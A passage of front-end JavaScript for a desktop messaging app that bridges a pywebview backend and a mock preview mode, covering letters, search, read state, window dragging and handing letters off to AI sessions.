      var motion = opened && cardMotion && cardMotion.playState === "paused" ? cardMotion : newCardMotion(opened);
      motion.play();
      var duration = motion.effect.getTiming().duration;
      var first, last, worst = 0, frames = 0, frame;
      function sample(t) {
        if (frames) worst = Math.max(worst, t - last);
        else first = performance.timeOrigin + t;
        last = t;
        frames++;
        frame = requestAnimationFrame(sample);
      }
      frame = requestAnimationFrame(sample);
      return new Promise(function (resolve) {
        // An occluded window may stop delivering animation frames during close.
        var settled = false;
        var timeout = setTimeout(finish, duration + 160);
        function finish() {
          if (settled) return;
          settled = true;
          clearTimeout(timeout);
          cancelAnimationFrame(frame);
          if (cardMotion === motion) {
            cardMotion = null;
            motion.cancel();
          }
          var mean = frames > 1 ? (performance.timeOrigin + last - first) / (frames - 1) : 0;
          resolve({first: first, frames: frames, mean: Math.round(mean * 10) / 10, worst: Math.round(worst * 10) / 10});
        }
        motion.finished.then(finish, finish);
      });
    },
    isPreview: function () {
      return !isPywebviewPresent();
    },

    getQueryParam: getQueryParam,

    parseHotkey: parseHotkey,

    utf8ByteLength: utf8ByteLength,

    formatCommitters: formatCommitters,

    hasBackend: function () {
      return isPywebviewPresent();
    },

    // The language for what a page draws before its data is here: the saved one once the handshake has given
    // it, until then this computer's.
    startLanguage: function () {
      return pywebviewReady || !isPywebviewPresent() ? DotBridgeI18n.lang() : systemLanguage();
    },

    onConnectFailed: function (fn) {
      connectFailedListeners.push(fn);
      if (connectFailed && !pywebviewReady) fn();
    },

    // A toast stands above the buttons at the bottom of what is open, never on them: anchors are the elements it
    // must clear, the first one that is on screen counts. With none it stays at the bottom edge.
    placeToast: function (toastEl, anchors) {
      var top = null;
      (anchors || []).some(function (el) {
        var box = el && typeof el.getBoundingClientRect === "function" ? el.getBoundingClientRect() : null;
        if (!box || !(box.height > 0)) return false;
        top = box.top;
        return true;
      });
      toastEl.style.setProperty("--toast-offset", top === null ? "" : Math.round(window.innerHeight - top) + "px");
      toastEl.classList.toggle("is-anchored", top !== null);
    },

    onReady: function (fn) {
      if (typeof fn !== "function") return;
      readyListeners.push(fn);
      if (pywebviewReady) {
        Promise.resolve().then(function () { fn(true); });
        return;
      }
      if (isPywebviewPresent()) {
        notifyPywebviewReady();
        var timer = setInterval(function () {
          if (pywebviewReady) clearInterval(timer);
          else notifyPywebviewReady();
        }, 500);
        setTimeout(function () {
          if (!pywebviewReady) showConnectFailed();
        }, 12000);
        return;
      }
      // Standalone preview (window.pywebview absent): wait for load, then fall back to mock
      if (document.readyState === "complete") {
        Promise.resolve().then(bootMockIfNeeded);
      } else {
        window.addEventListener("load", bootMockIfNeeded, { once: true });
      }
    },

    createRefresher: function (fn) {
      var inFlight = null;
      var queued = false;
      var queuedArgs = null;
      function run() {
        var callArgs = Array.prototype.slice.call(arguments);
        if (inFlight) {
          queued = true;
          queuedArgs = callArgs;
          return inFlight;
        }
        inFlight = Promise.resolve()
          .then(function () {
            return fn.apply(null, callArgs);
          })
          .catch(function () {
            // Prevent refresher from getting stuck after unexpected errors
          })
          .then(function () {
            inFlight = null;
            if (queued) {
              var nextArgs = queuedArgs || [];
              queued = false;
              queuedArgs = null;
              return run.apply(null, nextArgs);
            }
          });
        return inFlight;
      }
      return run;
    },

    applyInitialChrome: function () {
      if (DotBridgeData.isPreview()) {
        document.documentElement.setAttribute("data-preview", "1");
      }
      var qTheme = getQueryParam("theme");
      if (qTheme === "dark" || qTheme === "light") {
        document.documentElement.setAttribute("data-theme", qTheme);
        mockState.theme = qTheme;
      } else {
        var resolved = mockState.theme;
        if (resolved === "system") {
          resolved = window.matchMedia && window.matchMedia("(prefers-color-scheme: dark)").matches
            ? "dark"
            : "light";
        }
        document.documentElement.setAttribute("data-theme", resolved);
      }
    },

    drawer: async function (groups, version) {
      if (isPywebviewPresent()) {
        return callApi("drawer_data", [groups || null, Number.isInteger(version) ? version : null]);
      }
      return Promise.resolve(clone({
        ok: true,
        groups: await DotBridgeData.clientGroups(),
        pending: computeMockPending(),
        starred: mockState.starred,
        group_list_quiet_open: mockState.group_list_quiet_open === true,
        auto_handoff_offered: true,
        discovered: mockDiscovered(),
        reminder_mode: mockState.reminder_mode,
        hotkey: mockState.hotkey,
        hotkey_ready: getQueryParam("tray") !== "0",
        status: mockState.status,
        theme: mockState.theme,
        drawer_open: mockState.drawer_open,
        chat_open: mockState.chat_open,
        language: mockState.language
      }));
    },

    openChat: function (group, focus) {
      var targetFocus = focus || null;
      if (isPywebviewPresent()) {
        return callApi("open_chat", [group, targetFocus]);
      }
      clearDeviceTarget();
      mockState.active_group = group || mockState.active_group;
      mockState.active_focus = targetFocus;
      mockState.chat_open = true;
      if (targetFocus && typeof targetFocus === "string" && targetFocus.indexOf("warning:") === 0) {
        return Promise.resolve({
          ok: true,
          group: mockState.active_group,
          label: mockGroupLabel(mockState.active_group),
          filename: null,
          warning: targetFocus.slice(8)
        });
      }
      if (targetFocus && typeof targetFocus === "string") {
        var list = mockState.messagesByGroup[mockState.active_group] || [];
        var found = list.find(function (m) { return m.filename === targetFocus; });
        if (found && found.queue_key) {
          mockState.selected_queue_key = found.queue_key;
        }
      }
      return Promise.resolve({
        ok: true,
        group: mockState.active_group,
        label: mockGroupLabel(mockState.active_group),
        filename: targetFocus
      });
    },

    chatFocus: function (group, focus) {
      var targetFocus = focus || null;
      if (isPywebviewPresent()) {
        return callApi("client_chat_focus", [group, targetFocus]);
      }
      clearDeviceTarget();
      var targetGroup = group || mockState.active_group || (mockState.groups[0] && mockState.groups[0].group) || null;
      if (targetGroup) {
        mockState.active_group = targetGroup;
      }
      mockState.active_focus = targetFocus;
      if (targetFocus && typeof targetFocus === "string" && targetFocus.indexOf("warning:") === 0) {
        return Promise.resolve({
          ok: true,
          group: mockState.active_group,
          label: mockGroupLabel(mockState.active_group),
          filename: null,
          warning: targetFocus.slice(8)
        });
      }
      if (targetFocus && typeof targetFocus === "string") {
        var list = mockState.messagesByGroup[mockState.active_group] || [];
        var found = list.find(function (m) { return m.filename === targetFocus; });
        if (found && found.queue_key) {
          mockState.selected_queue_key = found.queue_key;
        }
      }
      return Promise.resolve({
        ok: true,
        group: mockState.active_group,
        label: mockGroupLabel(mockState.active_group),
        filename: targetFocus
      });
    },

    chatTarget: function () {
      if (isPywebviewPresent()) {
        return callApi("client_chat_target", [true]);
      }
      var qGroup = getQueryParam("group");
      if (!qGroup) {
        var peer = getQueryParam("device") || getQueryParam("peer") || mockState.active_device || readDeviceTarget();
        var target = mockDeviceTarget(peer === "1" || peer === "desk" ? desk.id : peer);
        if (target) return Promise.resolve(Object.assign({ chat_open: true }, target));
      }
      var effectiveGroup = mockState.active_group || (mockState.groups[0] && mockState.groups[0].group) || null;
      if (effectiveGroup && !findMockGroup(effectiveGroup)) {
        effectiveGroup = (mockState.groups[0] && mockState.groups[0].group) || null;
      }
      var rawFocus = mockState.active_focus;
      var result = {
        group: effectiveGroup,
        label: effectiveGroup ? mockGroupLabel(effectiveGroup) : null,
        filename: null,
        chat_open: Boolean(mockState.chat_open)
      };
      if (rawFocus && typeof rawFocus === "string") {
        if (rawFocus.indexOf("warning:") === 0) {
          result.warning = rawFocus.slice(8);
        } else {
          result.filename = rawFocus;
        }
      }
      return Promise.resolve(result);
    },

    searchMessages: function (group, commit, query, filters, allGroups) {
      if (isPywebviewPresent()) {
        return callApi("client_search_messages", [group, commit, query, filters, allGroups]);
      }
      function fold(value) { return value.normalize("NFKC").toUpperCase().toLowerCase(); }
      var matches = [];
      mockState.groups.forEach(function (g) {
        if (!allGroups && g.group !== group) return;
        (mockState.messagesByGroup[g.group] || []).forEach(function (m) {
          var day = m.time.slice(0, 10);
          if (m.local_body || m.format_error || (filters.sender && m.sender !== filters.sender) ||
              (filters.letter_type && m.type !== filters.letter_type) ||
              (filters.date_from && day < filters.date_from) || (filters.date_to && day > filters.date_to)) return;
          var body = mockState.mockBodies[m.key] || m.summary || "";
          if (fold(body).includes(fold(query.trim()))) {
            matches.push(Object.assign({}, m, {group: g.group, commit: mockCommit, label: g.label}));
          }
        });
      });
      matches.sort(function (a, b) { return b.time.localeCompare(a.time); });
      return Promise.resolve({ok: true, code: "ok", commit: commit, matches: matches});
    },

    chat: function (group, groups, version) {
      if (isPywebviewPresent()) {
        return callApi("chat_data", [group, groups || null, Number.isInteger(version) ? version : null]);
      }
      var target = group || mockState.active_group || (mockState.groups[0] && mockState.groups[0].group);
      var groupObj = findMockGroup(target) || mockState.groups[0];
      if (!groupObj) {
        return Promise.resolve({ ok: false, error: previewText("preview.no_groups") });
      }
      var msgs = (mockState.messagesByGroup[groupObj.group] || []).map(function (m) {
        var copy = clone(m);
        copy.label = groupObj.label || groupObj.group;
        copy.display_name = mockDisplayName(copy.sender, groupObj.group);
        if (!Array.isArray(copy.reply_default) && !copy.format_error) {
          // Whom a reply goes to, as the backend works it out (parser.reply_defaults): the sender unless gone (a muted
          // one too); to all, with the others but me and those gone or muted. A letter of mine: its recipients but
          // those gone or muted; none left, those still in.
          var gone = groupObj.departed_members || [];
          var silenced = groupObj.muted_members || [];
          var from = copy.sender || copy.from;
          var to = Array.isArray(copy.to) ? copy.to : [];
          var mine = to.filter(function (id) { return id !== groupObj.me && gone.indexOf(id) === -1; });
          var unmuted = mine.filter(function (id) { return silenced.indexOf(id) === -1; });
          if (unmuted.length) mine = unmuted;
          var first = from === groupObj.me ? mine : (gone.indexOf(from) === -1 ? [from] : []);
          copy.reply_default = first;
          copy.reply_all_default = from === groupObj.me ? mine.slice() : first.concat(to.filter(function (id) {
            return id !== groupObj.me && id !== from && gone.indexOf(id) === -1 && silenced.indexOf(id) === -1;
          }));
        }
        copy.seen = copy.folder === "inbox" && !copy.is_new;
        delete copy.is_new;
        return copy;
      });
      var mutedMembers = groupObj.muted_members || [];
      var members = (groupObj.members || []).map(function (id) {
        return {
          id: id,
          display_name: id === groupObj.me ? id : mockDisplayName(id, groupObj.group),
          departed: false,
          state: mutedMembers.indexOf(id) !== -1 ? "muted" : "active"
        };
      });
      var memberInfo = members.concat((groupObj.departed_members || []).map(function (id) {
        return {
          id: id,
          display_name: mockDisplayName(id, groupObj.group),
          departed: true,
          state: "departed"
        };
      }));
      var groupWarnings = (mockState.warnings || [])
        .filter(function (w) { return w.group === groupObj.group; })
        .map(function (w) {
          var copy = clone(w);
          copy.label = groupObj.label || groupObj.group;
          return copy;
        });
      return Promise.resolve({
        ok: true,
        group: groupObj.group,
        label: groupObj.label || groupObj.group,
        me: groupObj.me,
        exposure: groupObj.exposure || "private",
        muted: groupObj.muted === true,
        purpose: (groupObj.info && groupObj.info.purpose) || null,   // as chat_data: the reviewed GROUP.md's
        sha: mockCommit,
        truncated: 0,
        members: members,
        member_info: memberInfo,
        messages: msgs,
        warnings: groupWarnings,
        focus: mockState.active_focus || null
      });
    },

    closeChat: function () {
      if (isPywebviewPresent()) {
        return pywebviewReady ? callApi("close_chat", []) : closeWindow();
      }
      clearDeviceTarget();
      mockState.chat_open = false;
      return Promise.resolve({ ok: true, chat_open: false });
    },

    toggleDrawer: function (force) {
      var arg = typeof force === "boolean" ? force : null;
      if (isPywebviewPresent()) {
        return callApi("toggle_drawer", [arg]);
      }
      mockState.drawer_open = arg === null ? !mockState.drawer_open : arg;
      return Promise.resolve({ ok: true, drawer_open: mockState.drawer_open });
    },

    // Make region move the native window ("drawer" or "chat"). Only the left button on the region
    // itself drags: its buttons, links, fields and popups (dialogs, lists, menus) keep their presses.
    // Windows hands the press to the system move loop and keeps the place on release. macOS lets
    // pywebview's drag-region script move the window and reports the release. Preview pages are not
    // windows and do nothing.
    bindWindowDrag: function (region, name) {
      var hash = window.location.hash;
      var mode = hash === "#dotbridge-native" ? "page"
        : (hash === "#drawer" || hash === "#chat-window") ? "system" : null;
      if (!region || !mode) return;
      var exempt = "button, a, input, select, textarea, label, [role='button'], [role='switch'], [contenteditable='true'], " +
        "[role='dialog'], [role='listbox'], [role='menu']";
      var pressed = null;
      region.addEventListener("mousedown", function (ev) {
        var control = ev.target && ev.target.closest ? ev.target.closest(exempt) : null;
        var grab = ev.button === 0 && !(control && region.contains(control));
        // pywebview looks for its class on each press, after this capturing listener ran.
        region.classList.toggle("pywebview-drag-region", grab && mode === "page");
        if (!grab) return;
        if (mode === "system") {
          ev.preventDefault();
          callApi("client_window_drag", [name]);
        } else {
          pressed = { x: ev.screenX, y: ev.screenY };
        }
      }, true);
      if (mode !== "page") return;
      window.addEventListener("mouseup", function (ev) {
        if (!pressed) return;
        var moved = Math.abs(ev.screenX - pressed.x) + Math.abs(ev.screenY - pressed.y) > 2;
        pressed = null;
        region.classList.remove("pywebview-drag-region");
        if (moved) callApi("client_window_moved", [name]);
      }, true);
    },

    starTopic: function (group, filename, on) {
      var flag = Boolean(on);
      if (isPywebviewPresent()) {
        return callApi("star_topic", [group, filename, flag]);
      }
      var list = mockState.messagesByGroup[group] || [];
      var target = list.find(function (m) { return m.filename === filename; });
      if (target) {
        target.starred = flag;
        if (flag) {
          var exists = mockState.starred.some(function (s) {
            return s.filename === filename && s.group === group;
          });
          if (!exists) {
            mockState.starred.push({
              group: group,
              filename: filename,
              title: target.title
            });
          }
        } else {
          mockState.starred = mockState.starred.filter(function (s) {
            return !(s.filename === filename && s.group === group);
          });
        }
      }
      return Promise.resolve({ ok: true, starred: flag });
    },

    clientGroups: function () {
      if (isPywebviewPresent()) {
        return callApi("client_groups", []);
      }
      var groups = buildMockGroupsSummary();
      groups.forEach(function (group) {
        var messages = mockState.messagesByGroup[group.group] || [];
        group.new = messages.filter(function (m) { return m.unread && m.is_new; }).length;
      });
      return Promise.resolve(groups);
    },

    clientLetters: function (group) {
      if (isPywebviewPresent()) {
        return callApi("client_letters", [group]);
      }
      var groupObj = mockState.groups.find(function (g) { return g.group === group; }) || mockState.groups[0];
      var msgs = mockState.messagesByGroup[groupObj.group] || [];
      return Promise.resolve(clone({
        group: groupObj.group,
        sha: mockCommit,
        letters: msgs,
        members: groupObj.members || [],
        truncated: 0
      }));
    },

    clientBody: function (group, folder, filename) {
      if (isPywebviewPresent()) {
        return callApi("client_body", [group, folder, filename]);
      }
      var key = group + "/" + folder + "/" + filename;
      var rawText = mockState.mockBodies[key];
      if (rawText === undefined) {
        var list = mockState.messagesByGroup[group] || [];
        var found = list.find(function (m) { return m.filename === filename; });
        rawText = found ? found.summary : "";
      }
      return Promise.resolve({
        ok: true,
        commit: "53787fee44735b179d87493aea99343911c6678c",
        path: ".bridge/" + folder + "/" + filename,
        body: textToBlocks(rawText)
      });
    },

    getState: function (version) {
      if (isPywebviewPresent()) {
        return callApi("get_state", [Number.isInteger(version) ? version : null]);
      }
      var pendingLetters = computeMockPending().filter(function (p) { return p.kind !== "warning"; });
      var currentKey = mockState.selected_queue_key;
      var msg = currentKey ? findMockMessageByQueueKey(currentKey) : null;
      if (!msg && pendingLetters.length) {
        currentKey = pendingLetters[0].queue_key;
        msg = findMockMessageByQueueKey(currentKey);
      }
      var letter = null;
      if (msg && msg.pending) {
        var rawText = mockState.mockBodies[msg.key] || msg.summary || "";
        letter = {
          key: msg.queue_key,
          sender: msg.sender,
          title: msg.title,
          type: msg.type,
          format_error: null,
          translated_title: null,
          repo: msg.group,
          filename: msg.filename,
          commit: "53787fee44735b179d87493aea99343911c6678c",
          can_reply_all: Array.isArray(msg.to) && msg.to.length > 1,
          body: textToBlocks(rawText),
          translation_status: "same",
          translation_error: null,
          translated_body: null,
          analysis: {
            did: "",
            situation: "",
            said: msg.summary || "",
            risk_level: msg.risk_level || "low",
            suspicious_instructions: []
          },
          analysis_backend_label: mockBackendLabel(mockState.backend),
          analysis_error: null
        };
      }
      return Promise.resolve(clone({
        mode: "drawer",
        language: mockState.language,
        backend: { id: mockState.backend, label: mockBackendLabel(mockState.backend) },
        handoff_targets: mockDrawerTargets(),
        me: mockState.me,
        letters: pendingLetters.map(function (p) {
          return {
            key: p.queue_key,
            sender: p.sender,
            title: p.title,
            type: "提问",  // i18n: wire
            time: "",
            format_error: null,
            translated_title: null
          };
        }),
        current: letter ? letter.key : null,
        letter: letter,
        warnings: clone(mockState.warnings || []),
        busy: false
      }));
    },

    getChange: function (group, sha, path) {
      if (isPywebviewPresent()) {
        return callApi("get_change", [group, sha, path]);
      }
      var key = group + "/" + sha + "/" + path;
      var found = mockState.mockChanges && mockState.mockChanges[key];
      if (!found) {
        return Promise.resolve({
          ok: false,
          error: previewText("preview.diff_unreadable"),
          diff_note: previewText("preview.diff_unreadable")
        });
      }
      return Promise.resolve(clone(found));
    },

    ack: function (group, sha, paths) {
      if (isPywebviewPresent()) {
        return callApi("ack", [group, sha, paths]);
      }
      var before = (mockState.warnings || []).length;
      mockState.warnings = (mockState.warnings || []).filter(function (w) {
        var shown = (w.files || []).map(function (f) { return f.path; });
        return !(w.group === group && w.sha === sha && JSON.stringify(shown) === JSON.stringify(paths));
      });
      if (mockState.warnings.length === before) {
        return Promise.resolve({ ok: false, error: previewText("preview.warning_gone") });
      }
      syncMockCounts();
      return Promise.resolve({ ok: true });
    },

    select: function (queueKey) {
      if (isPywebviewPresent()) {
        return callApi("select", [queueKey]);
      }
      mockState.selected_queue_key = queueKey;
      return Promise.resolve({ ok: true });
    },

    retryOutbox: function (id) { return callApi("client_retry_outbox", [id]); },
    // Take back letters or read receipts that have not gone out: in the preview nothing waits, all have.
    cancelOutbox: function (ids) {
      if (isPywebviewPresent()) return callApi("client_cancel_outbox", [ids]);
      if (!Array.isArray(ids) || !ids.length) {
        return Promise.resolve({ ok: false, error: previewText("preview.invalid_args") });
      }
      return Promise.resolve({ ok: true, groups: [],
                               results: ids.map(function (id) { return { id: id, outcome: "gone" }; }) });
    },
    outboxDraft: function (id) { return callApi("client_outbox_draft", [id]); },

    // Unread here only: the letter waits again on this device; the remote stays read.
    markUnread: function (group, filename) {
      if (isPywebviewPresent()) return callApi("client_mark_unread", [group, filename]);
      var msg = (mockState.messagesByGroup[group] || []).find(function (m) { return m.filename === filename; });
      if (!msg || msg.read_by_me !== true) return Promise.resolve({ ok: false, error: previewText("preview.op_failed") });
      msg.pending = true;
      msg.local_unread = { at: Date.now() / 1000 };
      msg.queue_key = msg.queue_key || JSON.stringify([group, filename, "local"]);
      delete msg.handled;
      syncMockCounts();
      return Promise.resolve({ ok: true, groups: [group] });
    },

    unignore: function (group, filename) {
      if (isPywebviewPresent()) return callApi("client_unignore", [group, filename]);
      var msg = (mockState.messagesByGroup[group] || []).find(function (m) { return m.filename === filename; });
      if (!msg || !msg.handled || msg.handled.status !== "ignored") {
        return Promise.resolve({ ok: false, error: previewText("preview.op_failed") });
      }
      delete msg.handled;
      msg.pending = true;
      syncMockCounts();
      return Promise.resolve({ ok: true, groups: [group] });
    },

    markUnseen: function (group, filename, blob) {
      if (isPywebviewPresent()) return callApi("client_mark_unseen", [group, filename, blob]);
      var msg = (mockState.messagesByGroup[group] || []).find(function (m) { return m.filename === filename; });
      if (!msg) return Promise.resolve({ ok: false, error: previewText("preview.inbox_letter_missing") });
      msg.is_new = true;
      return Promise.resolve({ ok: true, groups: [group] });
    },

    markSeen: function (group, filename, blob) {
      if (isPywebviewPresent()) {
        return callApi("client_mark_seen", [group, filename, blob || null]);
      }
      var messages = mockState.messagesByGroup[group] || [];
      var msg = messages.find(function (m) { return m.folder === "inbox" && m.filename === filename; });
      if (!msg) return Promise.resolve({ ok: false, error: previewText("preview.inbox_letter_missing") });
      msg.is_new = false;
      return Promise.resolve({ ok: true });
    },

    markShown: function (group, filename, commit) {
      if (isPywebviewPresent()) {
        return callApi("client_mark_shown", [group, filename, commit]);
      }
      return Promise.resolve({ ok: true });
    },

    clientMarkRead: function (group, filename, blob) {
      if (isPywebviewPresent()) {
        return callApi("client_mark_read", [group, filename, blob || null]);
      }
      var messages = mockState.messagesByGroup[group] || [];
      var msg = messages.find(function (m) { return m.folder === "inbox" && m.filename === filename; });
      if (msg && msg.local_unread) {   // unread here only: read here again, nothing goes out
        delete msg.local_unread;
        msg.pending = false;
        syncMockCounts();
        return Promise.resolve({ ok: true, local: true, groups: [group] });
      }
      if (!msg || !msg.unread) return Promise.resolve({ ok: false, error: previewText("preview.unread_letter_missing") });
      msg.pending = false;
      msg.unread = false;
      msg.read_by_me = true;
      if (msg.read_by.indexOf(mockState.me) === -1) msg.read_by.push(mockState.me);
      syncMockCounts();
      // No "queued" (as markRead): the preview pushes no refresh, the page fetches the card again itself.
      return Promise.resolve({ ok: true, groups: [group], archives: Boolean(msg.archives),
                               tasks: [{ id: "mock-read-" + filename, group: group, filename: filename, kind: "read" }] });
    },

    markRead: function (queueKey) {
      if (isPywebviewPresent()) {
        if (!queueKey) {
          return Promise.resolve({ ok: false, error: previewText("preview.review_key_missing") });
        }
        return callApi("mark_read", [queueKey]);
      }
      var msg = findMockMessageByQueueKey(queueKey);
      if (!msg) return Promise.resolve({ ok: false, error: previewText("preview.pending_letter_missing") });
      if (msg.mock_fail_read_error) {
        return Promise.resolve({ ok: false, error: msg.mock_fail_read_error });
      }
      return DotBridgeData.clientMarkRead(msg.group, msg.filename).then(function (result) {
        // No "queued": the preview has no backend to push a refresh, so the page fetches the card again itself.
        return result.ok ? { ok: true, message: previewText("preview.read_pushed"), tasks: result.tasks } : result;
      });
    },

    // A handoff: what would go and where it can go (handoff_preview), then the target (handoff_confirm). The letters get
    // a record; those an AI got are marked as read, the others stay as they are.
    handoffPreview: function (refs) {
      if (isPywebviewPresent()) return callApi("handoff_preview", [refs]);
      if (!Array.isArray(refs) || !refs.length) {
        return Promise.resolve({ ok: false, error: previewText("preview.invalid_args") });
      }
      var letters = [];
      var blocked = [];
      var groups = [];
      refs.forEach(function (ref) {
        var msg = (mockState.messagesByGroup[ref.group] || []).find(function (m) { return m.filename === ref.filename; });
        var again = msg && !msg.pending && Array.isArray(msg.handoffs) && msg.handoffs.length;
        var error = !msg || !(msg.pending || again) ? previewText("preview.pending_letter_missing")
          : msg.pending && msg.mock_fail_handoff_error ? msg.mock_fail_handoff_error : null;
        if (error) {
          blocked.push({ group: ref.group, filename: ref.filename, blob: ref.blob || null, code: "blocked", error: error });
          return;
        }
        letters.push({ group: ref.group, filename: ref.filename, source: msg.pending ? "pending" : "note",
          title: msg.title || ref.filename });
        if (!groups.some(function (g) { return g.group === ref.group; })) {
          var groupObj = findMockGroup(ref.group);
          var folder = groupObj && groupObj.workdir ? groupObj.workdir : null;
          groups.push({ group: ref.group, label: groupObj ? groupObj.label : ref.group, workspace: folder,
            workspace_state: folder ? "linked" : "missing",
            reviewed_copy: "D:\\DotBridge\\data\\groups\\" + ref.group.replace(/\W/g, "-") + "\\repo\\.bridge",
            running_hooks: Boolean(folder && groupObj.session_hooks !== false && groupObj.running_hooks === true),
            // The reminder's tick as the working folder card has it: with no folder, what linking adds (Claude
            // is the sample analysis backend).
            session_hooks: Boolean(!folder || groupObj.session_hooks !== false), legacy_hooks: false });
        }
      });
      var token = "mock-handoff-" + (++mockHandoffCounter);
      mockHandoffPreviews[token] = refs;
      // Listed whether or not the hooks for running sessions are on there now.
      var sessions = groups.reduce(function (rows, g) { return rows.concat(mockSessions(g.group)); }, []);
      return Promise.resolve(clone({ ok: true, token: token, letters: letters, groups: groups,
        targets: mockDrawerTargets(), sessions: sessions, clipboard: mockClipboardParts(groups), blocked: blocked }));
    },

    // The sessions open in a group's working folder (C1 rows, the default first); none where its hooks are off.
    handoffSessions: function (group) {
      if (isPywebviewPresent()) return callApi("handoff_sessions", [group]);
      var groupObj = findMockGroup(group);
      var on = Boolean(groupObj && groupObj.workdir && groupObj.session_hooks !== false && groupObj.running_hooks === true);
      return Promise.resolve(clone({ ok: true, running_hooks: on, sessions: on ? mockSessions(group) : [] }));
    },

    // mode "new" or "running" (session: which one; none, the next to speak there); without a mode each group goes to
    // its default session, or to a new one. repo: only that repository's letters, copied (one of the preview's
    // clipboard rows).
    handoffConfirm: function (token, target, mode, session, repo) {
      if (isPywebviewPresent()) {
        var args = [token, target];
        if (repo) return callApi("handoff_confirm", [token, target, mode || null, session || null, repo]);
        if (mode !== undefined || session) args.push(mode === undefined ? null : mode);
        if (session) args.push(session);
        return callApi("handoff_confirm", args);
      }
      var refs = mockHandoffPreviews[token];
      if (!refs) {
        return Promise.resolve({ ok: false, code: "preview_changed", error: previewText("preview.handoff_preview_changed") });
      }
      var view = mockDrawerTargets();
      var option = view.options.find(function (o) { return o.id === target; });
      if (!option) {
        return Promise.resolve({ ok: false, code: "target_missing", error: previewText("preview.handoff_target_unavailable") });
      }
      var canRun = option.modes.indexOf("running") !== -1;
      return DotBridgeData.handoffPreview(refs).then(function (preview) {
        var parts = target === "clipboard" ? preview.clipboard : [];
        var part = parts.filter(function (row) { return repo ? row.repo === repo : parts.length === 1; })[0];
        if (parts.length && !part) return { ok: false, error: previewText("preview.invalid_args") };
        if (part) {
          preview.groups = preview.groups.filter(function (g) { return part.groups.indexOf(g.group) !== -1; });
        }
        var results = [];
        var now = Date.now() / 1000;
        preview.groups.forEach(function (g) {
          var into = preview.sessions.filter(function (s) {
            return canRun && g.running_hooks && s.group === g.group && (mode === "running" ? s.id === session : !mode && s.default);
          })[0] || null;
          var way = canRun && (mode === "running" || into) ? "running" : option.modes[0];
          var said = into ? { short: into.short, title: into.title } : null;
          var outcome = mockHandoffOutcome(option, g.workspace, way, g.running_hooks);
          preview.letters.filter(function (l) { return l.group === g.group; }).forEach(function (l) {
            var msg = (mockState.messagesByGroup[l.group] || []).find(function (m) { return m.filename === l.filename; });
            var record = { id: "rec-" + (++mockHandoffCounter), at: now, target: target,
              label: option.label, mode: way, outcome: outcome.outcome,
              code: outcome.code || null, claimed_at: null, session: said, can_wake: into ? into.can_wake : null,
              rung_at: null, note: outcome.outcome !== "failed" };
            if (outcome.outcome !== "failed") {
              (msg.handoffs || []).forEach(function (r) {   // it waits for no other session any more
                if (r.outcome === "queued_for_session") Object.assign(r, { outcome: "unclaimed", code: "withdrawn" });
              });
            }
            msg.handoffs = (msg.handoffs || []).concat([record]);
            if (outcome.outcome === "queued_for_session") mockSessionMeets(record, l.group, l.filename, into);
            results.push(Object.assign({ group: l.group, filename: l.filename, blob: null, mode: way, session: said,
              can_wake: into ? into.can_wake : null }, outcome));
          });
        });
        var ok = results.some(function (r) { return r.outcome !== "failed"; });
        var ways = results.map(function (r) { return r.mode; });
        var result = { ok: ok, target: { id: target, label: option.label },
          mode: ways.every(function (way) { return way === ways[0]; }) ? ways[0] : null,
          results: results,
          blocked: preview.blocked, groups: preview.groups.map(function (g) { return g.group; }) };
        if (preview.groups.length === 1) {
          result.workspace = preview.groups[0].workspace;
          result.note_path = ok ? "D:\\DotBridge\\data\\handoff\\g-0000000000000000\\0000.md" : null;
        }
        if (ok) {
          if (parts.length < 2) delete mockHandoffPreviews[token];
        } else {
          result.code = results[0].code;
          result.error = results[0].error;
        }
        return Promise.all(results.map(function (row) {
          if (!mockAiGotIt(row.outcome)) return { ok: false };
          return DotBridgeData.clientMarkRead(row.group, row.filename);
        })).then(function (reads) {
          result.tasks = [];
          reads.forEach(function (read, i) {
            results[i].read = read.ok;
            result.tasks = result.tasks.concat(read.tasks || []);
          });
          return result;
        });
      });
    },

    openHandoffNote: function (recordId) {
      if (isPywebviewPresent()) return callApi("client_open_handoff_note", [recordId]);
      return Promise.resolve({ ok: true });
    },

    // The only writer of the default target; null: none saved, each handoff asks.
    setHandoffDefault: function (id) {
      if (isPywebviewPresent()) return callApi("set_handoff_default", [id]);
      var view = mockDrawerTargets();
      if (id !== null && !view.options.some(function (o) { return o.id === id; })) {
        return Promise.resolve({ ok: false, error: previewText("preview.handoff_target_unavailable") });
      }
      mockState.handoff_default = id;
      writeStorage(HANDOFF_KEY, id);
      if (setupMock) setupMock.handoff_target = id;
      var result = { ok: true, targets: mockDrawerTargets() };
      if (id !== null) {
        result.message = previewText("preview.handoff_set", { label: view.options.find(function (o) { return o.id === id; }).label });
      }
      return Promise.resolve(clone(result));
    },

    setDeviceHandoffFolder: function (folder) {
      if (isPywebviewPresent()) return callApi("client_set_device_handoff_folder", [folder]);
      if (typeof folder !== "string" || !/^([A-Za-z]:[\\/]|\/)/.test(folder)) {
        return Promise.resolve({ ok: false, code: "workdir_invalid", error: previewText("preview.workdir_not_absolute") });
      }
      mockDeviceFolder = folder;
      return Promise.resolve({ ok: true, folder: folder });
    },

    markReadMany: function (keys) {
      if (isPywebviewPresent()) {
        return callApi("mark_read_many", [keys]);
      }
      return runMockBatch(keys, "markRead");
    },

    ignore: function (queueKey) {
      if (isPywebviewPresent()) {
        if (!queueKey) {
          return Promise.resolve({ ok: false, error: previewText("preview.review_key_missing") });
        }
        return callApi("ignore", [queueKey]);
      }
      var msg = findMockMessageByQueueKey(queueKey);
      if (msg) {
        msg.pending = false;
        msg.handled = { status: "ignored", at: Date.now() / 1000 };
      }
      syncMockCounts();
      return Promise.resolve({ ok: true });
    },

    openLetter: function (queueKey) {
      if (isPywebviewPresent()) {
        if (!queueKey) {
          return Promise.resolve({ ok: false, error: previewText("preview.review_key_missing") });
        }
        return callApi("open_letter", [queueKey]);
      }
      return Promise.resolve({ ok: true });
    },

    getSettings: function (group) {
      if (isPywebviewPresent()) {
        return callApi("get_settings", group ? [group] : []);
      }
      // Null when nothing was chosen, as from the app's backend, which always lists what was.
      var options = buildSetupBackendOptions(setupMock).options;
      var chosen = setupMock.backend || mockState.backend;
      return Promise.resolve(clone({
        backend: setupMock.choice_required && setupMock.backend ? null :
          (options.some(function (o) { return o.id === chosen; }) ? chosen : null),
        skip_notice: setupMockMsg(setupMock.language, "skip_notice"),
        options: options,
        language: mockState.language,
        tray_enabled: mockState.tray_enabled,
        portable: setupMock.portable,
        close_action: mockState.close_action,
        hotkey: mockState.hotkey,
        remarks: mockState.remarks[group || mockState.active_group] || {},
